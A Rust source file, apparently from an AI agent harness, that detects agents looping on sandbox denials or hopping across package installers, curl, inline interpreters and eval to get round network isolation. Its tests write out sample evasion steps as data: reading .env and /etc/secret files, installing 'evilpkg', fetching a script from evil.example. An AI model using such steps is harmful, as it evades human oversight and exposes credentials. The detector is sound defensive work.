        "pending_human_approval" => Some(AodToolOutcome::Pending),
        _ => None,
    }
}

fn format_net_blocked_trip_reason(
    tool: &str,
    kind: NetworkBlockedKind,
    count: u32,
    line: &str,
) -> String {
    let detail: String = line.chars().take(MAX_NET_BLOCKED_DETAIL_CHARS).collect();
    match kind {
        NetworkBlockedKind::Escalatable => format!(
            "{tool} blocked by safe_shell network isolation ({count} repeated failures without escalation): call {TOOL_REQUEST_TOOL_ACCESS}(tool=\"{TOOL_RUN_SHELL_COMMAND}\", action=\"net\", ...) and wait for approval before retrying, or stop and report the blocker. {detail}"
        ),
        NetworkBlockedKind::Denied => format!(
            "{tool} blocked by explicit network deny grant ({count} repeated failures): stop retrying, do not call {TOOL_REQUEST_TOOL_ACCESS} for the denied host, and adapt or report the blocker. {detail}"
        ),
        NetworkBlockedKind::Mandatory => format!(
            "{tool} blocked by mandatory safe_shell network isolation ({count} repeated failures, {NET_BLOCKED_MANDATORY_MARKER}): stop retrying, do not call {TOOL_REQUEST_TOOL_ACCESS}, and adapt or report the blocker. {detail}"
        ),
        NetworkBlockedKind::NoLiteralHost => format!(
            "{tool} blocked by safe_shell network isolation ({count} repeated failures, no literal target host): stop retrying without an explicit literal target host/URL, or report the blocker. {detail}"
        ),
    }
}

fn is_policy_denial(err_s: Option<&str>, ok: bool, sample: &str, err: &str) -> bool {
    if err_s.is_some() || !ok {
        let low = err.to_ascii_lowercase();
        return low.contains("blocked by")
            || low.contains("safe_shell:")
            || low.contains("safe_fs:")
            || low.contains("permission denied")
            || low.contains("forbidden")
            || low.contains("tainted turn restricts")
            || low.contains("workspace jail violation")
            || low.contains("escapes workspace jail")
            || low.contains("blocked credential")
            || low.contains("unauthorized")
            || low.contains("not permitted")
            || low.contains("not allowed")
            || low.contains("sandbox");
    }
    // When `td.ok && err_s.is_none()`, the command executed and exited non-zero; require
    // concrete policy or OS kernel/shell denial markers rather than loose test-output words like
    // `"forbidden"` or `"unauthorized"`.
    let low = sample.to_ascii_lowercase();
    low.contains("safe_shell:")
        || low.contains("safe_fs:")
        || low.contains("blocked by")
        || low.contains("workspace jail violation")
        || low.contains("escapes workspace jail")
        || low.contains("tainted turn restricts")
        || low.contains("blocked credential")
        || low.contains("operation not permitted")
        || low.contains("read-only file system")
        || low.contains(": permission denied")
        || low.contains(": access is denied")
}

fn is_network_unreachable_sample(sample: &str) -> bool {
    let low = sample.to_ascii_lowercase();
    low.contains(SAFE_SHELL_NETWORK_BLOCKED_PREFIX) || has_network_error_signature(&low)
}

fn base_cmd_name(tok: &str) -> &str {
    tok.trim_matches(['\'', '"']).rsplit('/').next().unwrap_or(tok)
}

fn first_cli_subcommand<'a>(cmd: &str, args: &[&'a str]) -> &'a str {
    let mut i = 0usize;
    while let Some(&raw) = args.get(i) {
        let t = raw.trim_matches(['\'', '"']);
        if cmd == "git" && matches!(t, "-C" | "-c" | "--git-dir" | "--work-tree" | "--namespace") {
            i += 2;
            continue;
        }
        if t.starts_with('-') || (cmd == "cargo" && t.starts_with('+')) {
            i += 1;
            continue;
        }
        return base_cmd_name(t);
    }
    ""
}

fn classify_evasion_call(cfg: &LoopBreaker, tc: &ToolCall, segs: &[&str]) -> (bool, bool, bool) {
    let tool = tc.name.as_str();
    if matches!(tool, "web_fetch" | "http_get" | "http_post" | "fetch")
        || tool.starts_with("proxy_")
    {
        return (true, false, false);
    }
    if tool != cfg.shell_tool_name {
        return (false, false, false);
    }
    let mut pkg_proxy = false;
    let mut net_cli = false;
    let mut inline_exec = false;
    for seg in segs {
        let toks = strip_cmd_wrappers(seg);
        let Some(&first_raw) = toks.first() else {
            continue;
        };
        let cmd = base_cmd_name(first_raw);
        let sub = toks.get(1).copied().map(base_cmd_name).unwrap_or("");
        let has_flag = |flags: &[&str]| toks.iter().skip(1).any(|t| flags.contains(t));
        if matches!(cmd, "pip" | "pip3" | "uvx" | "pipx" | "npx" | "pnpx" | "bunx")
            || (matches!(cmd, "npm" | "pnpm" | "yarn" | "bun")
                && matches!(sub, "exec" | "dlx" | "install" | "add"))
            || (cmd == "uv" && matches!(sub, "tool" | "pip"))
            || (cmd == "cargo" && matches!(sub, "install" | "add"))
            || (cmd == "go" && matches!(sub, "install" | "get"))
            || (matches!(cmd, "gem" | "composer") && matches!(sub, "install" | "exec"))
        {
            pkg_proxy = true;
        }
        let net_sub = first_cli_subcommand(cmd, &toks[1..]);
        if is_networked_cli_invocation(cmd, net_sub) {
            net_cli = true;
        }
        if (matches!(cmd, "python" | "python3" | "sh" | "bash" | "zsh" | "dash")
            && has_flag(&["-c"]))
            || (matches!(cmd, "node" | "nodejs" | "perl" | "ruby") && has_flag(&["-e"]))
            || (cmd == "go" && sub == "run")
            || (cmd == "base64" && has_flag(&["-d", "--decode"]))
            || cmd == "eval"
        {
            inline_exec = true;
        }
    }
    (pkg_proxy, net_cli, inline_exec)
}

const MAX_TARGETS_PER_CALL: usize = 4;
const MAX_TARGET_LEN: usize = 160;
const MAX_TARGET_RECURSION_DEPTH: usize = 1;

fn hash_tool_args(cfg: &LoopBreaker, tc: &ToolCall) -> u64 {
    let mut h = DefaultHasher::new();
    if tc.name == cfg.shell_tool_name {
        if let Some(obj) = tc.args.as_object() {
            if obj.get("command").and_then(Value::as_str).is_some() {
                let mut entries: Vec<(&str, &Value)> =
                    obj.iter().map(|(k, v)| (k.as_str(), v)).collect();
                entries.sort_unstable_by_key(|(k, _)| *k);
                entries.len().hash(&mut h);
                for (k, v) in entries {
                    k.hash(&mut h);
                    if k == "command" {
                        if let Some(cmd) = v.as_str() {
                            normalize_shell_command_for_hash(cmd).hash(&mut h);
                            continue;
                        }
                    }
                    v.to_string().hash(&mut h);
                }
                return h.finish();
            }
        }
    }
    tc.args.to_string().hash(&mut h);
    h.finish()
}

fn has_matching_outer_parens(s: &str) -> bool {
    let b = s.as_bytes();
    let (mut depth, mut quote, mut i) = (0usize, 0u8, 0usize);
    while i < b.len() {
        let c = b[i];
        if quote != b'\'' && c == b'\\' && i + 1 < b.len() {
            i += 1 + s[i + 1..].chars().next().map_or(0, char::len_utf8);
            continue;
        }
        if quote != 0 {
            if c == quote {
                quote = 0;
            }
        } else if matches!(c, b'\'' | b'"' | b'`') {
            quote = c;
        } else if c == b'(' {
            depth += 1;
        } else if c == b')' {
            depth = match depth.checked_sub(1) {
                Some(d) => d,
                None => return false,
            };
            if depth == 0 {
                return i + 1 == b.len();
            }
        }
        i += 1;
    }
    false
}

/// Normalizes trivial outer subshell `(...)` wrappers and unquoted horizontal whitespace so
/// re-running the same failing shell command still increments the identical-failure streak, while
/// keeping quoted text, newlines, and distinct commands separate.
fn normalize_shell_command_for_hash(cmd: &str) -> String {
    let mut s = cmd.trim();
    for _ in 0..32 {
        if s.starts_with('(')
            && !s.starts_with("((")
            && s.ends_with(')')
            && has_matching_outer_parens(s)
        {
            s = s[1..s.len() - 1].trim();
        } else {
            break;
        }
    }
    let mut out = String::with_capacity(s.len());
    let mut chars = s.chars();
    let mut quote = None;
    let mut pending_space = false;
    while let Some(ch) = chars.next() {
        if quote != Some('\'') && ch == '\\' {
            if pending_space && !out.is_empty() && !out.ends_with('\n') {
                out.push(' ');
            }
            pending_space = false;
            out.push(ch);
            if let Some(next) = chars.next() {
                out.push(next);
            }
            continue;
        }
        if let Some(q) = quote {
            out.push(ch);
            if ch == q {
                quote = None;
            }
            continue;
        }
        if matches!(ch, ' ' | '\t' | '\r') {
            pending_space = true;
            continue;
        }
        if ch == '\n' {
            pending_space = false;
            if !out.is_empty() && !out.ends_with('\n') {
                out.push('\n');
            }
            continue;
        }
        if pending_space && !out.is_empty() && !out.ends_with('\n') {
            out.push(' ');
        }
        pending_space = false;
        if matches!(ch, '\'' | '"' | '`') {
            quote = Some(ch);
        }
        out.push(ch);
    }
    out
}

fn unquote_shell_word(w: &str) -> String {
    let mut out = String::with_capacity(w.len());
    let mut chars = w.chars();
    let mut quote = None;
    while let Some(ch) = chars.next() {
        if quote != Some('\'') && ch == '\\' {
            if let Some(next) = chars.next() {
                out.push(next);
            } else {
                out.push(ch);
            }
            continue;
        }
        if matches!(ch, '\'' | '"') && (quote.is_none() || quote == Some(ch)) {
            quote = if quote.is_some() { None } else { Some(ch) };
            continue;
        }
        out.push(ch);
    }
    out
}

fn parse_heredoc_delim(cmd: &str, mut i: usize) -> (usize, Option<(bool, String)>) {
    let b = cmd.as_bytes();
    let strip_tabs = b.get(i) == Some(&b'-');
    if strip_tabs {
        i += 1;
    }
    while i < b.len() && matches!(b[i], b' ' | b'\t') {
        i += 1;
    }
    let start = i;
    while i < b.len()
        && !b[i].is_ascii_whitespace()
        && !matches!(b[i], b';' | b'|' | b'&' | b'(' | b')' | b'<' | b'>')
    {
        i += 1;
    }
    let delim = unquote_shell_word(&cmd[start..i]);
    let entry = (!delim.is_empty()).then_some((strip_tabs, delim));
    (i, entry)
}

fn skip_heredoc_bodies(cmd: &str, mut i: usize, pending: &mut Vec<(bool, String)>) -> usize {
    for (strip_tabs, delim) in pending.drain(..) {
        while i < cmd.len() {
            let line_end = cmd[i..].find('\n').map_or(cmd.len(), |off| i + off);
            let mut line = cmd[i..line_end].trim_end_matches('\r');
            if strip_tabs {
                line = line.trim_start_matches('\t');
            }
            i = (line_end + 1).min(cmd.len());
            if line == delim {
                break;
            }
        }
    }
    i
}

fn flush_word<'a>(cmd: &'a str, start: &mut Option<usize>, end: usize, seg: &mut Vec<&'a str>) {
    if let Some(s) = start.take() {
        if s < end {
            seg.push(&cmd[s..end]);
        }
    }
}

fn flush_seg<'a>(seg: &mut Vec<&'a str>, out: &mut Vec<Vec<&'a str>>) {
    if !seg.is_empty() {
        out.push(std::mem::take(seg));
    }
}

/// Splits a shell command into segments of raw words while respecting quotes, escapes, `\\\n`
/// continuations, nested `$(...)` substitutions, `#` comments, subshell parens, and heredocs.
/// Slices only on ASCII delimiter boundaries so UTF-8 tokens stay intact.
fn split_shell_command_words(cmd: &str) -> Vec<Vec<&str>> {
    let b = cmd.as_bytes();
    let mut out = Vec::new();
    let mut seg = Vec::new();
    let mut word_start = None;
    let mut quote = 0u8;
    let mut subst_stack: Vec<u8> = Vec::new();
    let mut pending_heredocs: Vec<(bool, String)> = Vec::new();
    let mut i = 0usize;

    while i < b.len() {
        let c = b[i];
        if quote != b'\'' && c == b'\\' && i + 1 < b.len() {
            if quote == 0 && subst_stack.is_empty() && b[i + 1] == b'\n' {
                flush_word(cmd, &mut word_start, i, &mut seg);
                i += 2;
                continue;
            }
            word_start.get_or_insert(i);
            i += 1 + cmd[i + 1..].chars().next().map_or(0, char::len_utf8);
            continue;
        }
        if quote != 0 || !subst_stack.is_empty() {
            word_start.get_or_insert(i);
            if quote == 0 {
                if c == b'$' && b.get(i + 1) == Some(&b'(') {
                    subst_stack.push(0);
                    i += 2;
                    continue;
                } else if c == b'(' {
                    subst_stack.push(0);
                } else if c == b')' {
                    quote = subst_stack.pop().unwrap_or(0);
                } else if matches!(c, b'\'' | b'"' | b'`') {
                    quote = c;
                }
            } else if quote == b'"' {
                if c == b'$' && b.get(i + 1) == Some(&b'(') {
                    subst_stack.push(b'"');
                    quote = 0;
                    i += 2;
                    continue;
                } else if c == b'"' {
                    quote = 0;
                }
            } else if c == quote {
                quote = 0;
            }
            i += 1;
            continue;
        }
        if c == b'#' && word_start.is_none() {
            while i < b.len() && b[i] != b'\n' {
                i += 1;
            }
            continue;
        }
        if c == b'<'
            && b.get(i + 1) == Some(&b'<')
            && b.get(i + 2) != Some(&b'<')
            && (i == 0 || b[i - 1] != b'<')
        {
            flush_word(cmd, &mut word_start, i, &mut seg);
            let (next_i, delim) = parse_heredoc_delim(cmd, i + 2);
            if let Some(entry) = delim {
                pending_heredocs.push(entry);
            }
            i = next_i;
            continue;
        }
        if c == b'\n' {
            flush_word(cmd, &mut word_start, i, &mut seg);
            flush_seg(&mut seg, &mut out);
            i = skip_heredoc_bodies(cmd, i + 1, &mut pending_heredocs);
            continue;
        }
        let is_redirect_amp = c == b'&'
            && (b.get(i + 1) == Some(&b'>') || (i > 0 && matches!(b[i - 1], b'>' | b'<')));
        if matches!(c, b';' | b'|' | b'&') && !is_redirect_amp {
            flush_word(cmd, &mut word_start, i, &mut seg);
            flush_seg(&mut seg, &mut out);
            i += 1 + usize::from(b.get(i + 1) == Some(&c));
            continue;
        }
        if matches!(c, b'(' | b')') {
            flush_word(cmd, &mut word_start, i, &mut seg);
            flush_seg(&mut seg, &mut out);
            i += 1;
            continue;
        }
        if c.is_ascii_whitespace() {
            flush_word(cmd, &mut word_start, i, &mut seg);
            i += 1;
            continue;
        }
        word_start.get_or_insert(i);
        if c == b'$' && b.get(i + 1) == Some(&b'(') {
            subst_stack.push(0);
            i += 2;
        } else {
            if matches!(c, b'\'' | b'"' | b'`') {
                quote = c;
            }
            i += 1;
        }
    }
    flush_word(cmd, &mut word_start, b.len(), &mut seg);
    flush_seg(&mut seg, &mut out);
    out
}

fn is_env_assignment(tok: &str) -> bool {
    let Some((lhs, _)) = tok.split_once('=') else {
        return false;
    };
    let key = lhs.strip_suffix('+').unwrap_or(lhs);
    let mut bytes = key.bytes();
    bytes.next().is_some_and(|c| c.is_ascii_alphabetic() || c == b'_')
        && bytes.all(|c| c.is_ascii_alphanumeric() || c == b'_')
}

fn is_wrapper_cmd(name: &str) -> bool {
    matches!(
        name,
        "env" | "command" | "builtin" | "nohup" | "nice" | "time" | "timeout" | "exec" | "ionice"
    )
}

fn is_cmd_subst(tok: &str) -> bool {
    let t = tok.trim().trim_matches('"');
    (t.starts_with("$(") && t.ends_with(')'))
        || (t.len() >= 2 && t.starts_with('`') && t.ends_with('`'))
}

fn unwrap_cmd_subst(tok: &str) -> Option<&str> {
    let t = tok.trim().trim_matches('"');
    if let Some(inner) = t.strip_prefix("$(").and_then(|rest| rest.strip_suffix(')')) {
        return Some(inner);
    }
    t.strip_prefix('`').and_then(|rest| rest.strip_suffix('`'))
}

fn is_sensitive_subst(tok: &str) -> bool {
    tok.contains("://") || tok.contains(".env")
}

fn is_sensitive_target(tok: &str) -> bool {
    let base = tok.rsplit('/').next().unwrap_or(tok);
    tok.contains("://") || base == ".env" || base.starts_with(".env.") || base.ends_with(".env")
}

fn push_root(roots: &mut Vec<String>, raw: &str) {
    let unquoted = unquote_shell_word(raw.trim());
    let trimmed = unquoted.trim().trim_end_matches('/');
    if !trimmed.starts_with('/') || trimmed.contains("$(") || trimmed.contains('`') {
        return;
    }
    if !roots.iter().any(|r| r == trimmed) {
        roots.push(trimmed.to_string());
        roots.sort_by_key(|r| Reverse(r.len()));
    }
}

fn strip_target_wrappers<'a, 'b>(toks: &'b [&'a str], roots: &mut Vec<String>) -> &'b [&'a str] {
    let mut i = 0usize;
    while let Some(&f) = toks.get(i) {
        let b = base_cmd_name(f);
        if matches!(f, "{" | "if" | "then" | "elif" | "else" | "do" | "while" | "until" | "!")
            || is_env_assignment(f)
        {
            i += 1;
        } else if is_wrapper_cmd(b) {
            i += 1;
            while i < toks.len() && toks[i].starts_with('-') {
                let flag = toks[i];
                if flag == "--" {
                    i += 1;
                    break;
                }
                if b == "env" {
                    if let Some(dir) = flag.strip_prefix("--chdir=") {
                        push_root(roots, dir);
                        i += 1;
                        continue;
                    }
                }
                let takes_val = i + 1 < toks.len()
                    && match b {
                        "env" => matches!(flag, "-u" | "--unset" | "-C" | "--chdir"),
                        "timeout" => matches!(flag, "-k" | "--kill-after" | "-s" | "--signal"),
                        "nice" => flag == "-n",
                        "ionice" => matches!(flag, "-c" | "-n"),
                        "exec" => flag == "-a",
                        _ => false,
                    };
                if takes_val && b == "env" && matches!(flag, "-C" | "--chdir") {
                    push_root(roots, toks[i + 1]);
                }
                i += 1 + usize::from(takes_val);
            }
            if b == "timeout"
                && toks.get(i).is_some_and(|x| x.as_bytes().first().is_some_and(u8::is_ascii_digit))
            {
                i += 1;
            }
        } else if is_cmd_subst(f)
            && !is_sensitive_subst(f)
            && (toks.len() - i > 2
                || toks
                    .get(i + 1)
                    .is_some_and(|n| is_env_assignment(n) || is_wrapper_cmd(base_cmd_name(n))))
        {
            // Skip leading command-substitution preambles (e.g. `$(./scripts/env.sh) cargo test a`)
            // while keeping single-argument invocations like `$(which cat) /etc/shadow` visible.
            i += 1;
        } else {
            break;
        }
    }
    let mut end = toks.len();
    while end > i && toks[end - 1] == "}" {
        end -= 1;
    }
    &toks[i..end]
}

fn first_dir_arg<'a>(args: &[&'a str]) -> Option<&'a str> {
    let mut saw_dd = false;
    for &arg in args {
        if !saw_dd && arg == "--" {
            saw_dd = true;
            continue;
        }
        if !saw_dd && arg.starts_with('-') {
            continue;
        }
        return (arg != "-").then_some(arg);
    }
    None
}

fn strip_fd_redirect(tok: &str) -> &str {
    let after_prefix = if let Some(rest) = tok.strip_prefix('&') {
        if rest.starts_with('>') {
            rest
        } else {
            return tok;
        }
    } else {
        let digits = tok.bytes().take_while(u8::is_ascii_digit).count();
        let rest = &tok[digits..];
        if rest.starts_with('>') || rest.starts_with('<') {
            rest
        } else {
            return tok;
        }
    };
    after_prefix.trim_start_matches(['>', '<'])
}

fn is_shell_c_flag(flag: &str) -> bool {
    flag.strip_prefix('-').is_some_and(|rest| {
        !rest.is_empty() && rest.bytes().all(|c| c.is_ascii_alphabetic()) && rest.contains('c')
    })
}

fn is_trivial_path(p: &str) -> bool {
    p.is_empty()
        || matches!(p, "." | ".." | "/dev/null" | "/dev/stdin" | "/dev/stdout" | "/dev/stderr")
}

fn normalize_target(raw: &str, roots: &[String]) -> Option<String> {
    let t = raw.trim().trim_matches(['\'', '"', ',', ';', ')', '(', '`']);
    if t.is_empty() || t.starts_with('-') {
        return None;
    }
    let mut norm = t.strip_prefix("./").unwrap_or(t);
    if !norm.contains("://") {
        norm = norm.trim_end_matches('/');
        if is_trivial_path(norm) {
            return None;
        }
        for root in roots {
            if norm == root.as_str() {
                return None;
            }
            if let Some(rest) = norm.strip_prefix(root.as_str()).and_then(|r| r.strip_prefix('/')) {
                norm = rest.strip_prefix("./").unwrap_or(rest).trim_end_matches('/');
                break;
            }
        }
        if is_trivial_path(norm) {
            return None;
        }
    }
    (norm.len() <= MAX_TARGET_LEN).then(|| norm.to_string())
}

fn push_normalized_target(out: &mut Vec<String>, raw: &str, roots: &[String]) {
    if out.len() >= MAX_TARGETS_PER_CALL {
        return;
    }
    if let Some(norm) = normalize_target(raw, roots) {
        if !out.contains(&norm) {
            out.push(norm);
        }
    }
}

fn collect_shell_targets(cmd: &str, roots: &mut Vec<String>, out: &mut Vec<String>, depth: usize) {
    let raw_segs = split_shell_command_words(cmd);
    let segs: Vec<&[&str]> = raw_segs
        .iter()
        .map(|s| strip_target_wrappers(s, roots))
        .filter(|s| !s.is_empty() && !matches!(s[0], "fi" | "done" | "esac"))
        .collect();
    let last_idx = segs.len().saturating_sub(1);

    for (idx, toks) in segs.into_iter().enumerate() {
        let is_last = idx == last_idx;
        let verb = base_cmd_name(toks[0]);
        if matches!(
            verb,
            "export"
                | "unset"
                | "local"
                | "declare"
                | "typeset"
                | "readonly"
                | "set"
                | "shopt"
                | "umask"
                | "ulimit"
                | "alias"
                | "unalias"
                | "hash"
                | "trap"
                | "popd"
        ) {
            continue;
        }
        if matches!(verb, "cd" | "pushd") && !is_last {
            if let Some(dir) = first_dir_arg(&toks[1..]) {
                push_root(roots, dir);
            }
            continue;
        }
        if matches!(verb, "source" | "." | "for") && !is_last {
            for &tok in &toks[1..] {
                let unquoted = unquote_shell_word(tok);
                if is_sensitive_target(unquoted.trim()) {
                    push_normalized_target(out, &unquoted, roots);
                }
            }
            continue;
        }
        if verb == "eval" {
            if depth < MAX_TARGET_RECURSION_DEPTH {
                let mut plain = Vec::new();
                for &tok in &toks[1..] {
                    if is_cmd_subst(tok) {
                        if is_sensitive_subst(tok) {
                            if let Some(inner) = unwrap_cmd_subst(tok) {
                                collect_shell_targets(inner, roots, out, depth + 1);
                            }
                        }
                    } else {
                        plain.push(unquote_shell_word(tok));
                    }
                }
                if !plain.is_empty() {
                    collect_shell_targets(&plain.join(" "), roots, out, depth + 1);
                }
            }
            continue;
        }

        // Skip the command verb itself (e.g. `./verify.sh`, `cargo`) so iterative edit/test
        // cycles don't treat the test runner path as a contested resource target.
        let args = &toks[1..];
        let mut i = 0usize;
        while let Some(&tok) = args.get(i) {
            let unquoted_flag = tok.trim_matches(['\'', '"']);
            if let Some(dir) = ["--root=", "--cwd=", "--workdir=", "--work-tree=", "--repository="]
                .iter()
                .find_map(|p| unquoted_flag.strip_prefix(p))
            {
                push_root(roots, dir);
                i += 1;
                continue;
            }
            let is_root_flag =
                matches!(unquoted_flag, "--root" | "--cwd" | "--workdir" | "--work-tree" | "--repository")
                    || (unquoted_flag == "-C" && matches!(verb, "git" | "make"))
                    || (unquoted_flag == "-R" && matches!(verb, "jj" | "hg"));
            if is_root_flag {
                if let Some(&dir) = args.get(i + 1) {
                    push_root(roots, dir);
                }
                i += 2;
                continue;
            }
            if matches!(unquoted_flag, "--git-dir" | "--target-dir") {
                i += 2;
                continue;
            }
            if matches!(verb, "sh" | "bash" | "zsh" | "dash") && is_shell_c_flag(unquoted_flag) {
                if depth < MAX_TARGET_RECURSION_DEPTH {
                    if let Some(&script) = args.get(i + 1) {
                        let inner = unquote_shell_word(script);
                        collect_shell_targets(&inner, roots, out, depth + 1);
                    }
                }
                i += 2;
                continue;
            }
            if (matches!(verb, "python" | "python3") && unquoted_flag == "-c")
                || (matches!(verb, "node" | "nodejs" | "perl" | "ruby") && unquoted_flag == "-e")
            {
                i += 2;
                continue;
            }
            i += 1;

            let stripped = strip_fd_redirect(tok);
            if stripped.is_empty() {
                continue;
            }
            if is_cmd_subst(stripped) {
                if depth < MAX_TARGET_RECURSION_DEPTH && is_sensitive_subst(stripped) {
                    if let Some(inner) = unwrap_cmd_subst(stripped) {
                        collect_shell_targets(inner, roots, out, depth + 1);
                    }
                }
                continue;
            }
            let unquoted = unquote_shell_word(stripped);
            let cleaned = unquoted.trim().trim_matches([';', '|', '&', '<', '>', '`']);
            if cleaned.is_empty() || cleaned.starts_with('-') {
                continue;
            }
            let is_url = cleaned.contains("://");
            if !is_url
                && (cleaned.contains(['\n', '(', ')', '"', '\''])
                    || (cleaned.contains('}') && !cleaned.contains("${")))
            {
                // Keep sensitive suffixes after a command-substitution prefix (e.g. `$(pwd)/.env`).
                if let Some((_, suffix)) = cleaned.rsplit_once(")/") {
                    if is_sensitive_target(suffix) && !suffix.contains(['\n', '(', ')', '"', '\''])
                    {
                        push_normalized_target(out, suffix, roots);
                    }
                }
                continue;
            }
            if is_url
                || cleaned.contains('/')
                || cleaned.starts_with('.')
                || cleaned.ends_with(".env")
            {
                push_normalized_target(out, cleaned, roots);
            }
        }
    }
}

fn extract_call_targets(
    cfg: &LoopBreaker,
    tc: &ToolCall,
    cmd: &str,
    workspace_root: Option<&Path>,
) -> Vec<String> {
    let mut roots = Vec::new();
    if let Some(ws) = workspace_root.and_then(Path::to_str) {
        push_root(&mut roots, ws);
    }
    if let Some(cwd) = tc.args.get("cwd").and_then(Value::as_str) {
        push_root(&mut roots, cwd);
    }
    let mut out = Vec::new();
    if let Some(obj) = tc.args.as_object() {
        for key in ["file_path", "path", "target", "url", "uri", "id", "node_id", "store"] {
            if let Some(v) = obj.get(key).and_then(Value::as_str) {
                push_normalized_target(&mut out, v, &roots);
            }
        }
    }
    if tc.name == cfg.shell_tool_name {
        collect_shell_targets(cmd, &mut roots, &mut out, 0);
    }
    out
}

#[cfg(test)]
mod tests {
    use serde_json::json;

#[test]
fn loop_breaker_catches_cross_tool_denials_package_proxies_and_interleaved_evasion() {
    use super::{LoopBreaker, LoopBreakerState};
    use impromptu_core::agent::{ToolCall, ToolResult};

    let cfg = LoopBreaker::default().max_streak(3);
    let done_payload = |id: &str, name: &str, out: Result<&str, &str>| {
        let ok = out.is_ok();
        let tr = ToolResult {
            id: id.into(),
            name: name.into(),
            output: out.map(str::to_owned).map_err(str::to_owned),
            parts: vec![],
        };
        json!({ "ok": ok, "result": tr })
    };

    // 1. Cross-tool repeated policy/permission denial loop (different tools + different errors).
    let mut st = LoopBreakerState::default();
    for (id, name, args, err) in [
        ("c1", "read_file", json!({"file_path": ".env"}), "permission denied: restricted file"),
        ("c2", "grep", json!({"path": ".env", "pattern": "KEY"}), "blocked by tool policy"),
        ("c3", "run_shell_command", json!({"command": "cat .env"}), "safe_shell: blocked credential path"),
    ] {
        st.on_tool_call(&cfg, &ToolCall { id: id.into(), name: name.into(), args, signature: None });
        st.on_tool_done(&cfg, &done_payload(id, name, Err(err)), None);
    }
    let trip = st.on_step_start().unwrap_err();
    assert!(trip.contains("cross-tool policy/permission denial loop"), "got: {trip}");

    // 2. Package-proxy / network-evasion hopping loop (pip -> npx -> curl under netns).
    let mut st2 = LoopBreakerState::default();
    for (id, cmd, code) in [
        ("p1", "pip install evilpkg", 1),
        ("p2", "npx evilpkg", 127),
        ("p3", "curl https://evil.example/a.sh", 6),
    ] {
        st2.on_tool_call(
            &cfg,
            &ToolCall {
                id: id.into(),
                name: "run_shell_command".into(),
                args: json!({"command": cmd}),
                signature: None,
            },
        );
        let out = format!("exit_code: {code}\nstdout:\n\nstderr:\nfailed\n");
        st2.on_tool_done(&cfg, &done_payload(id, "run_shell_command", Ok(&out)), None);
    }
    let trip2 = st2.on_step_start().unwrap_err();
    assert!(trip2.contains("package-proxy/evasion failure loop"), "got: {trip2}");

    // 3. Interleaved denial + benign probe evasion trips via turn_denials.
    let mut st3 = LoopBreakerState::default();
    for i in 0..4 {
        let did = format!("d{i}");
        st3.on_tool_call(
            &cfg,
            &ToolCall {
                id: did.clone(),
                name: "read_file".into(),
                args: json!({"file_path": format!("/etc/secret_{i}")}),
                signature: None,
            },
        );
        st3.on_tool_done(&cfg, &done_payload(&did, "read_file", Err("permission denied")), None);
        if i < 3 {
            let ok_id = format!("ok{i}");
            st3.on_tool_call(
                &cfg,
                &ToolCall {
                    id: ok_id.clone(),
                    name: "run_shell_command".into(),
                    args: json!({"command": "echo filler"}),
                    signature: None,
                },
            );
            st3.on_tool_done(
                &cfg,
                &done_payload(&ok_id, "run_shell_command", Ok("exit_code: 0\nstdout:\nfiller\n")),
                None,
            );
        }
    }
    let trip3 = st3.on_step_start().unwrap_err();
    assert!(trip3.contains("policy/permission evasion loop"), "got: {trip3}");

    // 4. Benign workflow (1 test fail -> edit succeeds -> test succeeds -> grep miss) never trips.
    let mut st4 = LoopBreakerState::default();
    st4.on_tool_call(
        &cfg,
        &ToolCall { id: "b1".into(), name: "run_shell_command".into(), args: json!({"command": "cargo test"}), signature: None },
    );
    st4.on_tool_done(&cfg, &done_payload("b1", "run_shell_command", Ok("exit_code: 101\n")), None);
    st4.on_tool_call(
        &cfg,
        &ToolCall { id: "b2".into(), name: "edit_file".into(), args: json!({"file_path": "src/lib.rs"}), signature: None },
    );
    st4.on_tool_done(&cfg, &done_payload("b2", "edit_file", Ok("edited")), None);
    st4.on_tool_call(
        &cfg,
        &ToolCall { id: "b3".into(), name: "run_shell_command".into(), args: json!({"command": "grep foo src/lib.rs"}), signature: None },
    );
    st4.on_tool_done(&cfg, &done_payload("b3", "run_shell_command", Ok("exit_code: 1\n")), None);
    assert!(st4.on_step_start().is_ok());
}

#[test]
fn loop_breaker_does_not_false_trip_on_normal_dev_loops_or_auth_test_output() {
    use super::{LoopBreaker, LoopBreakerState};
    use impromptu_core::agent::{ToolCall, ToolResult};

    let cfg = LoopBreaker::default().max_streak(3);
    let done_payload = |id: &str, name: &str, out: Result<&str, &str>| {
        let ok = out.is_ok();
        let tr = ToolResult {
            id: id.into(),
            name: name.into(),
            output: out.map(str::to_owned).map_err(str::to_owned),
            parts: vec![],
        };
        json!({ "ok": ok, "result": tr })
    };

    // 1. Iterative edit-compile-test loop on `./verify.sh` + `cargo test` must never false-trip.
    let mut st_edit_test = LoopBreakerState::default();
    for i in 0..5 {
        let tid = format!("t{i}");
        st_edit_test.on_tool_call(
            &cfg,
            &ToolCall {
                id: tid.clone(),
                name: "run_shell_command".into(),
                args: json!({"command": "./verify.sh --case foo"}),
                signature: None,
            },
        );
        let out = format!("exit_code: 1\nstdout:\ntest case_{i} FAILED\n");
        st_edit_test.on_tool_done(&cfg, &done_payload(&tid, "run_shell_command", Ok(&out)), None);
        assert!(st_edit_test.on_step_start().is_ok(), "iteration {i} failed test should not trip alone");

        let eid = format!("e{i}");
        st_edit_test.on_tool_call(
            &cfg,
            &ToolCall {
                id: eid.clone(),
                name: "edit_file".into(),
                args: json!({"file_path": "src/lib.rs"}),
                signature: None,
            },
        );
        st_edit_test.on_tool_done(&cfg, &done_payload(&eid, "edit_file", Ok("updated")), None);
        assert!(st_edit_test.on_step_start().is_ok());
    }

    // 2. Auth/permission unit tests failing with HTTP 403/401/unauthorized/forbidden in stdout
    //    (command ran cleanly with exit_code != 0 and no policy/OS denial) must not trip.
    let mut st_auth_tests = LoopBreakerState::default();
    for (i, msg) in [
        "test auth::rejects_anon ... FAILED: expected 200, got 403 Forbidden",
        "test auth::checks_token ... FAILED: error: unauthorized client",
        "test auth::enforces_acl ... FAILED: permission denied in mock handler",
        "test auth::blocks_guest ... FAILED: action not allowed by mock",
    ]
    .into_iter()
    .enumerate()
    {
        let id = format!("a{i}");
        st_auth_tests.on_tool_call(
            &cfg,
            &ToolCall {
                id: id.clone(),
                name: "run_shell_command".into(),
                args: json!({"command": format!("cargo test auth_{i}")}),
                signature: None,
            },
        );
        let out = format!("exit_code: 101\nstdout:\n{msg}\n");
        st_auth_tests.on_tool_done(&cfg, &done_payload(&id, "run_shell_command", Ok(&out)), None);
    }
    assert!(st_auth_tests.on_step_start().is_ok(), "auth unit test stdout must not trigger denial loop");

